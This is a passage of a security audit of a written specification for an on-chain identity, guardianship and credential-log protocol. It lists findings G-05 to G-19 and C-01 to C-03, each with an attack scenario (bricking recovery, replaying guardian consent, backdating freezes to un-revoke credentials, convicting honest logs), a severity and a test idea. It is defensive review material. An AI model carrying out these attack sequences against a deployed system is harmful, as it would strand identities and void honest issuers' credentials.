- **Anchors:** SPEC-04:104 (Pass 1: "ONLY a durable `guardian_slot` closure with `observed_height <= limit_h` halts the slot"); SPEC-05:45 (same rule at `h_anchor`); SPEC-04:157 (`retain_active`: "EXCEPT when the spending transaction itself later confirms at height `h_confirmed > eff_h(R + 1)` … so stateful and cold verifiers converge"); SPEC-04:128-129 (closures are written on mempool or shallow spends after authentication); schemas/invocation.schema.json#/$defs/JournalEntry/oneOf/0/properties/body (`observed_height` has no defined meaning; `spend_txid` is optional); SPEC-00:51,133 (SL-ARCH-003).
- **Attack:** The disposer, or guardian G2 itself (the slot is `either_of_2`), broadcasts a low-fee halt of G2's seal at tip 100. Any authenticated request that cites slot 2 at verifier V1 writes a closure with `observed_height=100`. A 2-of-2 ward contract is anchored at 101. The halt confirms at 105, or is evicted. V1 evaluates at `h_anchor` and finds the slot halted, so the contract fails with `GUARDIAN_INACTIVE`. A cold verifier V2 sees the slot unspent at 101 and finds the contract valid. Whether `observed_height` means the tip or the tip+1 (and whether `spend_txid` is present) flips more cases.
- **Property violated:** Historical verdicts should be deterministic; anchored contracts should "NEVER break"; SL-ARCH-003.
- **Why the spec permits it:** The "confirmed later supersedes" convergence rule (F-37) exists only for the `0x0f` carry-over. Pass 1 and SPEC-05 apply the local, request-timed `observed_height` directly to `h_anchor`.
- **Expected vs required verifier behaviour:** Expected: historical evaluation uses only spends confirmed at or below `h_anchor`. As written, the local closure halts the slot.
- **Severity guess:** HIGH. Concluded contracts split across verifiers, steerable with one mempool transaction plus control over request timing.
- **Phase-2 test idea:** V1 journal pre-seeded with a `guardian_slot` closure at `obs=100`; V2 with an empty journal. Halt confirmed at 105, contract at 101. Compare `verify_contract_assents`. Repeat with the halt never confirming, and with a `0x0f` snapshot at eff_h=103.

### G-06 The Path-2 anti-brick exemption covers only a superseded `B_1`; hostile custodians of any other lineage can brick emancipation
- **Anchors:** SPEC-04:193 rule (3) ("Path-1 … MUST remain strictly fail-closed `ORIGIN_STATUS_INCOMPLETE` on any unspent pre-trigger P2WSH… Path-2 … exempt … on superseded `B_1`"); rule (2) (handles only an unspent childhood `0x0c` FIRSTUPDATE); SPEC-04:213 (the anti-brick list names `B_1` only); SPEC-04:259 (the handover is applied inside the Phase-1 loop).
- **Attack:** A childhood `0x0c` moved ward W from `B_1` to `B_c` (new custodians N). Later N make an authorized transfer of `B_c` to a fresh P2WSH `P_x` that is never spent. At majority, the court's Path-2 `0x0c` to the subject's `B_rec` matures, but `B_c` is an unspent pre-trigger P2WSH that is not "superseded `B_1`", so there is no exemption. The result is fail-closed or `GUARDIAN_TRANSFER_PENDING`, permanently. *Path-1 trap:* the deposed custodians lock the superseded `B_1` into `P_x`. When honest N run `capacity/1`+`u_xfer`+`u_self` on `B_c`, the result is "strictly fail-closed" at `H_self`. If that happens inside the loop, a later Path-2 recovery cannot get past it either.
- **Property violated:** "A malicious guardian cannot permanently brick court-ordered `0x0c` emancipation"; liveness of the subject's path to autonomy.
- **Why the spec permits it:** The exemption names `B_1` literally. Path-1 failure is fail-closed rather than "not yet complete".
- **Expected vs required verifier behaviour:** Expected: the exemption covers every superseded pre-trigger binding, and a Path-1 failure leaves the subject in State 3. As written, it fails closed.
- **Severity guess:** HIGH. One hostile custodian set after a childhood recovery permanently blocks autonomy.
- **Phase-2 test idea:** Childhood `0x0c` promoting `B_c` at 2000 (pre-T). `B_c` transferred to `P_x` at 3000. Court `0x0c` to `B_rec` at 9000, maturity at 10008, plus `u_self`. Expect State 4. Second case: `P_x` on `B_1`, with Path 1 run on `B_c`.

### G-07 Checks on `b2_reg` leak into the supposedly pre-`b2_reg` inertness filter (a thief with the hot key can force a fail-closed brick)
- **Anchors:** SPEC-04:241 ((i)-(v) run "strictly BEFORE" the `b2_reg` truncation check and are "ALWAYS inert"); SPEC-04:245 ((iv) "if `txs[T_offer]` exists and references `b2_reg` whose history is truncated before `h_offer` … fails closed"; consent is matched by name when `b2_reg` is missing from `names[]`); SPEC-04:246 ((v) needs the `b2_reg` FIRSTUPDATE); SPEC-04:247 ((vi) "confirmed and proven not an `OP_NAME_FIRSTUPDATE`", with no statement of whether that is checked per tx or per outpoint; a missing `b2_reg` fails closed); SPEC-04:242; SPEC-02:68 (absence is per txid); SPEC-02:249 (the vout is an arbitrary uint32).
- **Attack:** A thief holding the hot `B_1` key of a State-4 origin registers name N. Its FIRSTUPDATE tx F has the name output at vout 0 and change at vout 1. The thief confirms an owner-authored `T_offer` on N, then `T_rebind` with `0x13(b2_reg=(F,1))` (or `(F,0xFFFFFFFF)`). F exists, so it is not absent, but `names[]` holds no lineage `(F,1)`. A verifier checking the outpoint treats the `0x13` as inert. A verifier checking the tx, with name-matched consent, gets past (i)-(v), finds `b2_reg` missing in (vi), and returns `ORIGIN_STATUS_INCOMPLETE` at `h_13` forever; a `0x0c` cannot get past `h_13`. Variant: use a non-`NameStr` name for N plus truncated history before `h_offer`, so (iv) fails closed before (v) can make it inert.
- **Property violated:** SPEC-04:242: a compromised hot key can never "trigger `ORIGIN_STATUS_INCOMPLETE` via a bogus/missing `b2_reg`, or brick `0x0c`".
- **Why the spec permits it:** Nothing requires `b2_reg_vout` to exist or to address the name output. (iv) contains a truncation fail-closed that runs before (v).
- **Expected vs required verifier behaviour:** Expected: inert. As written: undecided.
- **Severity guess:** HIGH (borderline MEDIUM). Two transactions plus one registration permanently brick the identity at some verifiers.
- **Phase-2 test idea:** ChainView with tx F (name output at vout 0, P2WPKH change at vout 1) and `names[N].registration=(F,0)`; `T_offer` at 1000; `0x13(F,1)` at 1010; evaluate live at 1200 and expect inert, with `B_1` admitted. Repeat with vout `0xFFFFFFFF`, and with truncated history plus a non-`NameStr` name.

### G-08 Deposed holders of the ward's name key keep a veto over court recovery until majority (and can freeze the ward)
- **Anchors:** SPEC-04:276 ("Ward `0x10` sovereignty preserved at 0 active guardians"); SPEC-04:217; SPEC-04:153-155 (`0x0f` changes only slots, never the name key); SPEC-04:192 (the veto is lost only in State 3); SPEC-04:213 and SPEC-02:272 (an owner-authored `0x15..0x1f` frame freezes `B_1`; whether a `0x10` after `first_error_height` still counts is unspecified); SPEC-04:196.
- **Attack:** Parents P hold the 2-of-2 key for ward name `B_1` and are removed from all slots by a `0x0f`. The court then tries a `0x0c` to `B_n`, controlled by the new guardians. P cancel every attempt with one cheap update each, for up to 18 years. Optionally they also write a `0x15` frame so live admission under `B_1` is frozen, while their later `0x10`s still count. The only remedies are `capacity/1` (emancipating a minor on-chain) or `end/1`.
- **Property violated:** Guardianship replacement and the remedy for it (SL-ORIG-015); protection of the ward.
- **Why the spec permits it:** The veto follows control of the name key, not guardianship status, and there is no court override path.
- **Expected vs required verifier behaviour:** Expected: after a roster change removes them, custodians lose the veto (or the court gets an override with a longer delay). As written, the veto persists.
- **Severity guess:** MEDIUM-HIGH. A realistic family-law scenario in which the identity is held hostage, plus a split on `0x10`s after the frame.
- **Phase-2 test idea:** `0x0f` at 1000 strips all slots. `T_rec` at 2000, P's `0x10` at 2001, repeat. Then a `0x15` frame at 3000, `T_rec` at 3100, P's `0x10` at 3101; check whether the cancel counts.

### G-09 The window between maturity and activation has no veto, so a rogue court pair plus one censored block can seize a voluntary rebind
- **Anchors:** SPEC-04:257 (activation only at `h_act ≥ h_13+D`, "strictly gated on `pending_rec is None`"; "any `pending_rec` opened while `awaiting_activation == true` permanently bars `0x10`"); SPEC-04:254; SPEC-04:259-263; SPEC-04:207,211,215 (the JSON `seq`/`supersedes` are fixed through `binding_id`).
- **Attack:** Adult A rebinds with h_13=1000 and D=1008. A rogue `disposer+arbiter` pair pays a miner to leave A's activation out of block 2008 and include their `T_rec` instead. That `T_rec` lands in Phase 4 while `awaiting_activation` is true, so `0x10` is barred and their target is promoted. They can also chain junk `0x0c`s (an abort plus a new `T_rec` in the same block) so that A never sees a Phase 1 with `pending_rec=None`. A separate problem: a genuine court intercept delayed one block past maturity gets `seq=k+2` on chain while its JSON says `k+1`/`supersedes B_1`, so the promoted binding is permanently `ORIGIN_BINDING_INVALID`.
- **Property violated:** The State-4 adult's veto (SPEC-04:217,262); continuity of the identity.
- **Why the spec permits it:** The anti-thief bar applies unconditionally in the gap, activation cannot happen before `h_13+D`, and the gap length is unbounded.
- **Expected vs required verifier behaviour:** Expected: the owner of the matured binding keeps a veto. As written, the seizure succeeds.
- **Severity guess:** MEDIUM. Needs a colluding recovery pair plus one censored block (or a slow owner).
- **Phase-2 test idea:** Block 2008 contains `T_rec` and no activation; activation at 2009; a `0x10` on `b2_reg` at 2010 must be ignored; promotion at maturity. Repeat with a `T_rec` whose JSON is `seq=k+1` landing at 2008.

### G-10 An incoming guardian's assent is not bound to the specific `seallink-guardian/1` record (replay across slots, wards and terms)
- **Anchors:** SPEC-04:116,120,130 (the verification steps omit `target_id`, `party_name` and origin checks); schemas/contract.schema.json#/$defs/AssentPayload (`target_id`, `party_id`, optional `guardian_context`); SPEC-05:41 (`target_id==contract_id` only for contracts); schemas/runner-contract.schema.json#/$defs/OriginBundle/properties/guardian_assent_anchors (keyed by "guardian record `object_id` (or … assent `content_addr`)"); registry `0x01`; SPEC-02:210-212 (the `0x01` input rules are written for grants).
- **Attack:** Guardian G signs assent α for appointment X (ward A, slot 1, calendar term). Within 72h, the institutions of ward B anchor α and cite it for a `0x0d` appointing G to ward B, slot 2, with an indefinite term, and G becomes active there without consent. A presenter can also map both anchor keys to different txids, so verifiers that look up by different keys disagree on `zero_authority`. Assent anchors built with the grant input rules (same-block inputs) versus Profile W alone also diverge.
- **Property violated:** The incoming guardian's consent (D26-FORK-5); determinism.
- **Why the spec permits it:** No target-binding rule for `target_type="seallink-guardian/1"`; a map with two possible keys.
- **Expected vs required verifier behaviour:** Expected: `target_id==id(this guardian/1)`, `party_name==guardian.name`, matching origin. The text is silent.
- **Severity guess:** MEDIUM. Forged consent and liability exposure; bounded by the 72h TTL.
- **Phase-2 test idea:** `0x0d` for ward B carrying an assent whose `target_id` is `id(record X)`; expect `zero_authority`. Separately, a two-key anchor map with conflicting txids.

### G-11 Keys for the childhood-`0x0c` disjointness check come from an off-chain JSON the spec says is never required
- **Anchors:** SPEC-04:193 rule (2) ("Extract pre-trigger keys directly from the childhood `0x0c` `NameBinding.owner_policy` (already committed on chain)"); SPEC-04:211 ("superseded intermediate `0x0c` recovery bindings are NEVER required"); SPEC-04:61; SPEC-02:241 (the frame carries only `binding_id` and the target).
- **Attack:** The childhood binding `B_c` keeps an unspent P2WSH FIRSTUPDATE whose keys are hidden. At emancipation the presenter (an impersonating custodian) omits the `B_c` JSON. Verifier A fails closed, B skips the check (key reuse goes undetected), and C latches "unknown", which makes Path 1 fail closed. Three different outcomes for the same chain.
- **Property violated:** Emancipation disjointness; determinism; the minimal-backup claim.
- **Why the spec permits it:** The policy is on chain only as a hash.
- **Expected vs required verifier behaviour:** The spec needs to say whether the JSON is mandatory or the check is skipped.
- **Severity guess:** MEDIUM.
- **Phase-2 test idea:** Path-2 emancipation where the policy shares a key with the hidden `B_c` policy; present the JSON versus withhold it.

### G-12 Same-block `0x10` on a recovery opened by an intercept: Phase 3 and Phase 4b disagree
- **Anchors:** SPEC-04:262 (an intercept-opened `pending_rec` is "eligible for Phase-4b same-block `0x10`") vs SPEC-04:264 (Phase 4b handles only cancels "against transitions opened in Phase 4"); SPEC-04:227.
- **Attack:** A `pending_reb` is open. The court's `T_rec` intercepts it at H. The `B_1` owner, in State 4, spots `binding_id` in the mempool and confirms `0x10(H_rec)` in block H. Implementations following Phase 3 cancel and restore `B_1`; implementations following Phase 4b literally skip the cancel and the recovery matures.
- **Property violated:** Agreement on the active binding.
- **Why the spec permits it:** Two contradictory scope statements.
- **Expected vs required verifier behaviour:** One rule.
- **Severity guess:** MEDIUM.
- **Phase-2 test idea:** Intercept and `0x10` in the same block; compare `active_id` after `D_rec`.

### G-13 A `0x13` confirmed while a `0x0c` recovery is pending is not listed as inert
- **Anchors:** SPEC-04:241-247 (no "pending_rec open" condition); SPEC-04:258 (overlap is defined only against `pending_reb`); SPEC-04:263 (only a same-block `0x0c` beats `0x13`); SPEC-04:216.
- **Attack:** `pending_rec` opens at 1000 (`D_rec`=1008). The State-4 owner confirms `T_rebind` at 1100 (D=144). Implementation A treats it as inert. Implementation B opens a concurrent `pending_reb` that matures at 1244 with `supersedes=B_k`, then collides with the recovery promotion at 2008.
- **Property violated:** Determinism of the automaton.
- **Why the spec permits it:** The inertness list is incomplete.
- **Expected vs required verifier behaviour:** Expected: inert. Undefined in the text.
- **Severity guess:** MEDIUM-LOW (the owner usually has `0x10` anyway).
- **Phase-2 test idea:** The sequence above; compare the state at 1300 and at 2010.

### G-14 `retain_vacant` carries an `initial_vacant` slot into revision 2 or later: is `0x12` still legal, and which commitment applies?
- **Anchors:** SPEC-04:118 ("permitted ONLY from `initial_vacant` at `revision = 1`"), 138-142, 156 (renumbering), 158; guardian.schema `GuardianRecord` (initial `revision` const 1); origin.schema `guardian_policy.slots[]`.
- **Attack:** Revision 2 carries old slot 3's initial vacant as new slot 1. The institutions then `0x12` it. Verifier A reads the slot as still `initial_vacant` with record revision 1 and makes it `active`. Verifier B reads the current revision as 2, classes this as "any other spend", and marks the slot `contested_burned`. Separately, verifiers that look up the commitment by slot number (origin slot 1) disagree with those that look it up by outpoint (origin slot 3).
- **Property violated:** Agreement on the guardian set, and therefore on contract validity.
- **Why the spec permits it:** The state label after carry-over is undefined.
- **Expected vs required verifier behaviour:** Needs a rule.
- **Severity guess:** MEDIUM-LOW.
- **Phase-2 test idea:** A `0x0f` with `retain_vacant` and renumbering, then a `0x12`; ask for the slot state.

### G-15 The lifetime `MAX_AUTOMATON_STEPS` budget can be burned in advance by a temporary controller (a brick recovery cannot fix)
- **Anchors:** SPEC-04:258 (1024 state-mutating steps across [`h_bind`, `eval_h`], then fail closed); SPEC-04:242 (the cap resets on each promotion); SPEC-04:230 (the 257-hop limit); SPEC-04:213 (`0x0c` rescues `B_1` defects only).
- **Attack:** A temporary controller (a thief, or the seller of an agent identity) runs about 30 cycles. Each cycle is 16 self-cancelled `0x13`s plus one promoting `0x13`, about 35 steps, at roughly 144 blocks per cycle. After about 1050 steps every evaluation returns `ORIGIN_STATUS_INCOMPLETE`, and a later rescue `0x0c` only adds steps.
- **Property violated:** Recoverability; the anti-DoS intent.
- **Why the spec permits it:** The budget is per lifetime rather than per window, and promotions reset the 16-cap.
- **Expected vs required verifier behaviour:** Expected: a per-binding or per-window budget, or a `0x0c` that resets it.
- **Severity guess:** MEDIUM.
- **Phase-2 test idea:** Script the cycles and find the height where the refusal begins; then attempt a rescue.

### G-16 The HASH160 disjointness check covers only compressed key encodings
- **Anchors:** SPEC-04:193 rule (1) ("`HASH160(02||x) != h20 && HASH160(03||x) != h20` … mathematically proving disjointness"); SPEC-02:152-153.
- **Attack:** A custodian uses key K before the trigger in `P2PKH(HASH160(04||x||y))` (or a hybrid 06/07 encoding), or hides K behind `OP_HASH160 <h20>` in a non-template P2WSH. Later K appears in the emancipated policy and the check passes.
- **Property violated:** The "proof" of disjointness.
- **Why the spec permits it:** The check is incomplete.
- **Expected vs required verifier behaviour:** Also test 65-byte encodings and the revealed witness stack.
- **Severity guess:** LOW (a fresh key defeats the check anyway).
- **Phase-2 test idea:** An uncompressed P2PKH pre-trigger output followed by emancipation with the compressed form of the same key.

### G-17 Some status-spine transitions are undefined (a second `capacity/1` from `emancipated`; a `capacity/1` before `h_bind`)
- **Anchors:** SPEC-04:49-54; SPEC-04:193 ("pre-`h_bind` autonomy"); SPEC-04:258 (the loop covers [`h_bind`, `eval_h`]); SPEC-04:217 ("for any confirmed `capacity/1`").
- **Attack:** The capacity authority spends the successor status seal with another `capacity/1`. Verifier A goes `incomplete` (a brick); verifier B treats it as re-emancipation with a new `h_capacity_anchor`. Separately, a `capacity/1` at `h_cap < h_bind` is never visited by the loop, so verifiers disagree on the State-3 lockout.
- **Property violated:** Determinism.
- **Why the spec permits it:** The transition table is incomplete.
- **Expected vs required verifier behaviour:** Needs explicit rows.
- **Severity guess:** LOW.
- **Phase-2 test idea:** Status spends in both orders; compare state and `0x10` validity.

### G-18 A guardian's `NamePin` `owner_policy` must match exactly, while issuers survive key rotation on `(name, registration)`
- **Anchors:** SPEC-04:104 ("approving guardian's own `(name, registration, owner_policy)` is live"); SPEC-04:41,116 (the commitment covers the full `NamePin`); SPEC-04:43,46.
- **Attack:** An initial guardian rotates their cold owner key between issuance and `0x12`, so the commitment opening no longer matches the live pin and the slot is dead for good. A guardian who rotates after activation is inactive under exact-match verifiers but active under continuity verifiers, so the quorum splits, and a malicious guardian can flip between the two.
- **Property violated:** Liveness; determinism.
- **Why the spec permits it:** Different continuity rules for issuers and guardians.
- **Expected vs required verifier behaviour:** Needs one rule.
- **Severity guess:** LOW-MEDIUM.
- **Phase-2 test idea:** A guardian rotates `owner_policy` at h+10; evaluate a live grant and a historical contract.

### G-19 Miners can manipulate timestamps or reorg at the majority and deadline boundaries
- **Anchors:** SPEC-04:174-178; SPEC-04:193 (`block_times[h_rec+D] >= T`; a childhood recovery promoted before T "MUST remain `GUARDIAN_TRANSFER_PENDING`"); SPEC-04:217 (`cancel_block_time < T`); SPEC-04:213 (depth is checked only at the live tip).
- **Attack:** Colluding miners hold MTP below T. That extends the former guardians' veto and turns an emancipating `0x0c` that matures near T into a "childhood" one, which needs another full delay. Alternatively, a one-block reorg pushes a last-block `0x10` to `h_rec+D`.
- **Property violated:** Timing guarantees at the boundary.
- **Why the spec permits it:** The rules use MTP and exact block boundaries.
- **Expected vs required verifier behaviour:** Margins or a fixed buffer.
- **Severity guess:** LOW.
- **Phase-2 test idea:** `block_times` sequences with MTP stalled 1 second below T.

### Defended (no-exploit) observations
- Institutions swapping the initial guardian: the opening is checked against the salted `NamePin` commitment (SPEC-04:41,116).
- A disposer or challenger veto spend disguised as `0x0e`: both `CastToBool` selectors must be false, with an exact 4-item witness (SPEC-04:125; SPEC-02:117).
- Unconfirmed `0x12`/`0x0d`/`0x0e`/`0x0f` spends burning slots: they are ignored until confirmed (SPEC-04:130).
- A reorg or eviction bringing back a halted guardian: the durable `(origin_id, outpoint)` closure plus the spend-first walk (SPEC-04:128-129).
- `0x0f` renumbering bringing back a halted slot: closures are keyed by outpoint, not slot (SPEC-04:128; invocation.schema `ClosureSubject` `guardian_slot`).
- A later `0x0f` shortening an earlier revision's delay: `eff_h` is monotonic and `h_roster ≥ eff_h(R)` (SPEC-04:161).
- Replaying a retired-key `T_offer`, or forging `B_2` consent: the script must be unchanged over [`h_offer`, `h_13`] and the `consent_utxo` needs `B_2`'s SIGHASH_ALL over `T_rebind` (SPEC-04:238-239,245).
- A same-block race between `0x0c` and `0x13`: Phase 4 processes `0x0c` first, with no burn (SPEC-04:263).
- A thief silencing the victim's `0x10` by spamming `B_1` past 16384 updates: eligibility is by `u_idx`, and an over-cap `B_1` makes the `0x13` inert or aborted (SPEC-04:213,243,248).
- An unrelated re-registration of the same spelling cancelling a recovery: only the `active_reg` lineage is scanned (SPEC-04:217).
- A registrar tainting a name with `link.origin`: a non-self-funded FIRSTUPDATE `link.origin` is inert (SPEC-04:62; SPEC-02:152).
- Hostile custodians locking a superseded `B_1` to a burn P2WSH to stop Path 2: exempted explicitly for `B_1` itself (SPEC-04:193). See G-06 for other lineages.
- A former guardian's retroactive `0x0b` burning a successor's slot: `zero_authority` is scoped to that one tenure (SPEC-04:130).
- Replaying approvals across slots or wards: the digest binds slot, `guardian_name` and the payload's `guardian_context` (SPEC-04:86,105).
- A guardian squatting another guardian's pubkey in its own `link.grant` to be counted twice: signer keys and policy keys must be pairwise disjoint (SPEC-04:86,104).
- A pre-acquisition seller re-anchoring an old origin after `valid_from_height`: the issuer role is checked at `h_origin`, and `h_origin < h_firstupdate` still applies (SPEC-04:35,56,61).
- `0x0c` targets that are non-`NameStr`, not self-funded, late, or previously seen: deterministic `aborted_rec_invalid`, keeping `B_k` (SPEC-04:209-210,228).
- Legacy, Taproot or over-cap `b2_reg`: inert through (v)/(vi) (SPEC-04:246-247).
- A former guardian cancelling in the same block as emancipation: `h_emancipated < h_cancel` is strict (SPEC-04:193,217).
- Cycles or deep chains through guardian origins: the per-branch depth limit of 8 (SPEC-04:130).
- Exhausting the recovery seal: after 257 hops `recovery_burned` is set and `B_k` keeps admitting (SPEC-04:208,230).
- By design, not exploits: a thief holding a live owner key can veto every `0x0c` (live-owner veto, SPEC-04:217); the end authority can end an adult with `end/1`; whoever holds the `status_seal` can cause an institutional DoS (SPEC-04:196,275).

---

## C — Contracts, Credentials & `0x14` Transparency Logs (sub-reviewer C, verbatim)

### C-01 Mode 4 `cp_next_raw_hex` convicts an honest log whose in-flight checkpoint confirms after a name-state change (rotation window, `destAddress`-less renewal, `link.<role>` rotation, theft)
- **Anchors:** SPEC-05:L238 (raw path convicts on a "conclusively invalid BIP-340 role signature on `parsed_cp` itself (`link.<role>` at `h_cp_next` …)" within the 8-code set); L230 (9-code set: `WIRE_SIGNATURE`, `WIRE_DUPLICATE`, `CHAIN_SCRIPT_UNSUPPORTED`, `NAME_OWNER_MISMATCH`, `NAME_ROLE_CHANGED`, `NAME_WRITER_UNVERIFIED`, `CRED_ISSUER_CLOSED`, `NAME_NOT_FOUND`, `NAME_VALUE_INVALID`); L233-L237 (raw/structured predicate); L176 (`issuer.owner_policy` re-verified at each object's own `h`); L128/L170 (custody chain "enforced **unconditionally**" on log endpoints when `log_root_height < h_seg`); L240 (100% CLOSE); L167/L193 (closure checked across whole lineage). SPEC-02:L154 (non-owner-authored update ⇒ effective value `{}`), L155 (transfer resets `writer_verified`), L156 (custody break / `h_seg`). SPEC-03:L38 (`name_update` without `destAddress` moves the name). Schema `log.schema.json#/$defs/LogCheckpoint/properties/payload/properties/issuer` (`RoleIssuerPin` with `owner_policy` + `role_policy`); `#/$defs/LogFraudProof/oneOf/2/properties/cp_next_raw_hex`, which the prover chooses to supply.
- **Attack:** Needs no privileges; the attacker only watches the chain. Log L has valid cp_1..cp_k. The operator signs cp_{k+1} with `issuer.owner_policy = P1` and `role_policy = K1` and broadcasts it. Before or in the same block as its confirmation, one of these confirms: (a) a planned cold rotation tx1 P1→P2, so the value is inert `{}` and the writer is unverified until tx2; (b) a routine renewal sent without `destAddress`, which is an accidental transfer; (c) a `link.<role>` rotation K1→K2; (d) a custody break by a thief, after which the victim's automated heartbeat checkpoint confirms after `h_seg`; (e) an owner-authored update whose value is `NAME_VALUE_INVALID`. The attacker then submits `seallink-log-fraud/1` with `fraud_mode = invalid_checkpoint_chain`, `cp_prev = cp_k` (authenticated at its own pre-change height) and `cp_next_raw_hex = bytes(cp_{k+1})`, whose SHA-256 equals the on-chain `0x14` commitment.
- **Property violated:** Honest logs must not be convictable. Historical items are promised to survive routine `owner_policy` rotation (L176) and theft (SPEC-02 L156: "can NEVER brick pre-theft eternal credentials, logs, or records").
- **Why the spec permits it:** "`cp_next_raw_hex` MUST convict … whenever the anchored successor bytes … fail ANY successor invariant — including conclusively invalid BIP-340 role signature on `parsed_cp` itself", and it "refuses `CHAIN_FRAME_INVALID` **ONLY** if the anchored successor is 100% lawful". The 8-code set drops only `CRED_ISSUER_CLOSED`. Name-state codes caused by the operator's own lawful rotation, or by a thief, still count as conclusive. Neither the operator MUST rules (L173-L175) nor §8 warn against having a checkpoint in flight during a rotation.
- **Expected vs required verifier behaviour:** Expected: refuse cp_{k+1} as a head (non-closing) and refuse the fraud proof, because the operator never signed a contradiction. Required by the text: a durable `LOG_COMPROMISED` on L, which also kills every ancestor and descendant item verified through L's lineage.
- **Severity guess:** BLOCKER. One public proof permanently closes 100% of an honest issuer's history. Triggers (b)/(c) are routine, and (d) can be timed by an attacker; heartbeats force the victim to publish checkpoints after a theft.
- **Phase-2 test idea:** L0 seq1..3 valid. Self-update `link.cred` K1→K2 in block H. Confirm cp4 (signed by K1) in H, and in a variant at H+1. Run the `log_fraud` runner with `cp_prev = cp3` and `cp_next_raw_hex = hex(cp4)`. Repeat for: tx1-only owner rotation; renewal to a fresh P2WPKH; a non-`SIGHASH_ALL` transfer (custody break) followed by cp4; an owner update that is `NAME_VALUE_INVALID`. Expected: REFUSE with zero closures. CLOSE confirms the hypothesis. Then check that a pre-H credential now refuses `LOG_COMPROMISED`.

### C-02 A backdated `0x0b(role="log_seal")` freeze silently un-revokes credentials, launders operator fraud, and makes the log permanently irrevocable
- **Anchors:** SPEC-05:L111 (`reg_h <= h_c <= inclusion_height`); L114 (optional `log_id` scope that propagates to descendants); L117 (a)(b)(c); L183 (EOL-equivalent frozen head, heartbeat stops); L206 (stale-rollback exception plus ratchet-down); L109 (`LOG_ENTRY_REVOKED` is non-closing; `allow_reinstatement`); L148 (frozen head exempt from heartbeat); L214 (fraud proofs return `CRED_ISSUER_CLOSED` for `h_cp >= h_c`, so no conviction); L210 ("forbidding deletion back to `D[0]`"); L253; SPEC-06:L211 (`LOG_ENTRY_REVOKED` never writes a closure).
- **Attack:** (a) A malicious or coerced issuer holding the cold owner key wants to un-revoke credential X, revoked at cp_5 (height h5). It self-updates with `0x0b(log_seal, h_c = h5, log_id = L)`. Every verifier now treats cp_4 as a permanent frozen head, so X reads "absent" and is admitted. Stateful verifiers that already saw X revoked are required to ratchet back down. This works even when `allow_reinstatement = false`, and no reinstatement record ever exists. The issuer then continues in a fresh root log L', which a scoped freeze does not reach. (b) An operator whose Mode 2/3/4 fraud is at h_f posts a freeze with `h_c <= h_f` before the proof lands. Proofs then return `CRED_ISSUER_CLOSED` instead of `LOG_COMPROMISED`, and with `h_c <= h_a` the omitted revocation disappears too. (c) An honest issuer responding to a `log_seal` theft that happened at t0 and was detected at t1 sets `h_c = t0`, and silently loses all of its own legitimate revocations in [t0, t1]. (d) A thief holding the log keys posts a permanent EOL. The owner's only remedy, a freeze, cannot add revocations either, so every outstanding item becomes irrevocable short of nuking all of them.
- **Property violated:** Revocations should be monotonic, deny-wins and auditable. The `allow_reinstatement = false` policy should hold. Fraud accountability (100% CLOSE) should not be avoidable.
- **Why the spec permits it:** L117(b): "the last confirmed `0x14` checkpoint strictly at `h_cp < h_c` is treated as an EOL-equivalent frozen head … preserving all historical items confirmed `< h_c` permanently". L117(c): "MUST ratchet `journal.log_heads[log_id]` down to that authenticated pre-freeze head". Revocations after `h_c` (deny direction, harmless even if forged) are discarded together with issuances (admit direction).
- **Expected vs required verifier behaviour:** Expected: revocations after `h_c` stay effective, and only issuances and reinstatements after `h_c` are dropped; fraud observed at or before the freeze still convicts. Required by the text: ADMIT X, and the fraud proof is refused with `CRED_ISSUER_CLOSED`.
- **Severity guess:** HIGH. This is an issuer-side un-revoke with no trace, and it fails open in the prescribed honest compromise response.
- **Phase-2 test idea:** Issue X at seq2, revoke it at seq5, then confirm `0x0b(log_seal, h_c = h5)`. Run the `credential` runner cold (head = cp4) and warm (`JournalSeed` head = cp6), both with `allow_reinstatement = false`; per the spec text both ADMIT, which confirms. Then run a Mode 2 or 3 proof with cp_b ≥ h_c and expect `CRED_ISSUER_CLOSED` with zero closures.

### C-03 Queued pre-rotation state records: a prover-supplied `rec_b_inclusion` forces strict `h_intro` evaluation, defeating the promised `[h_a, h_b]` leniency (Mode 2c, Mode 3(i), Mode 3d)
- **Anchors:** SPEC-05:L230 (ii) checks are "strictly at the proven introduction height `h_intro` when `rec_b_inclusion` is present"; (iii) the `0x0b` back-date guard uses strict `<`; (iv) the leniency applies only "when `rec_b_inclusion` is omitted" and is meant "to ensure honest operators rotating `link.<role>` or `owner_policy` with already-signed queued records never trigger false `LOG_COMPROMISED`". Also L219 (2c), L222 (i) (`delta == 1`, "conclusively invalid signature/role/`0x0b`"), L225 (3d), L116. Schema `log.schema.json#/$defs/LogFraudProof/oneOf/0,1/properties/rec_b_inclusion` (optional, chosen by the prover); `#/$defs/LogRevocation/properties/payload/properties/issuer`.
- **Attack:** The operator signs revocation R under P1/K1 at t0. At h1 it rotates `link.cred` K1→K2, or the owner P1→P2, or (as an emergency) rotates and posts `0x0b(cred, h_c)`. It then flushes its queue, introducing R at cp_j with `h_intro ≥ h1`. A watcher builds a Mode 3 absent-slot proof with `cp_a = cp_{j-1}`, `cp_b = cp_j`, `rec_b = R`, and supplies `rec_b_inclusion`. At `h_intro` this yields `NAME_ROLE_CHANGED`, `NAME_OWNER_MISMATCH` or `WIRE_SIGNATURE` (or `CRED_ISSUER_CLOSED`, because the `0x0b` confirmed before `h_intro`). All are conclusive, so `LOG_COMPROMISED`. Even without the inclusion proof, the prover can pick a `cp_a` later than h1 so that `[h_a, h_b]` excludes K1.
- **Property violated:** The spec's explicit honest-operator guarantee for queued records.
- **Why the spec permits it:** The leniency in (iv) depends on the inclusion proof being omitted, and that choice belongs to the adversarial prover. The strict guard in (iii) orders only `0x0b` against introduction, not rotations, and it is satisfied by the natural emergency order (break, then flush).
- **Expected vs required verifier behaviour:** Expected: a record that was valid under any policy active between signing and introduction is non-conclusive, so REFUSE. Required by the text: CLOSE (100%).
- **Severity guess:** HIGH. The kill switch is reached by the normal emergency sequence (rotate or break, then flush revocations of credentials the attacker issued).
- **Phase-2 test idea:** Using the fixture above, run Mode 3 (absent-slot, `delta == 1`) with and without `rec_b_inclusion`, and with `cp_a` before and after the rotation. Also run Mode 2c: R1 valid at cp_a, then a reinstatement R2 signed before the rotation and introduced after it. Expected: REFUSE.

### C-04 Contract seal keys and outpoint are never bound to parties, and the on-chain `keys.arbiter` is excluded from the neutrality check, so one party can terminate a `both_together` or `arbiter` contract alone
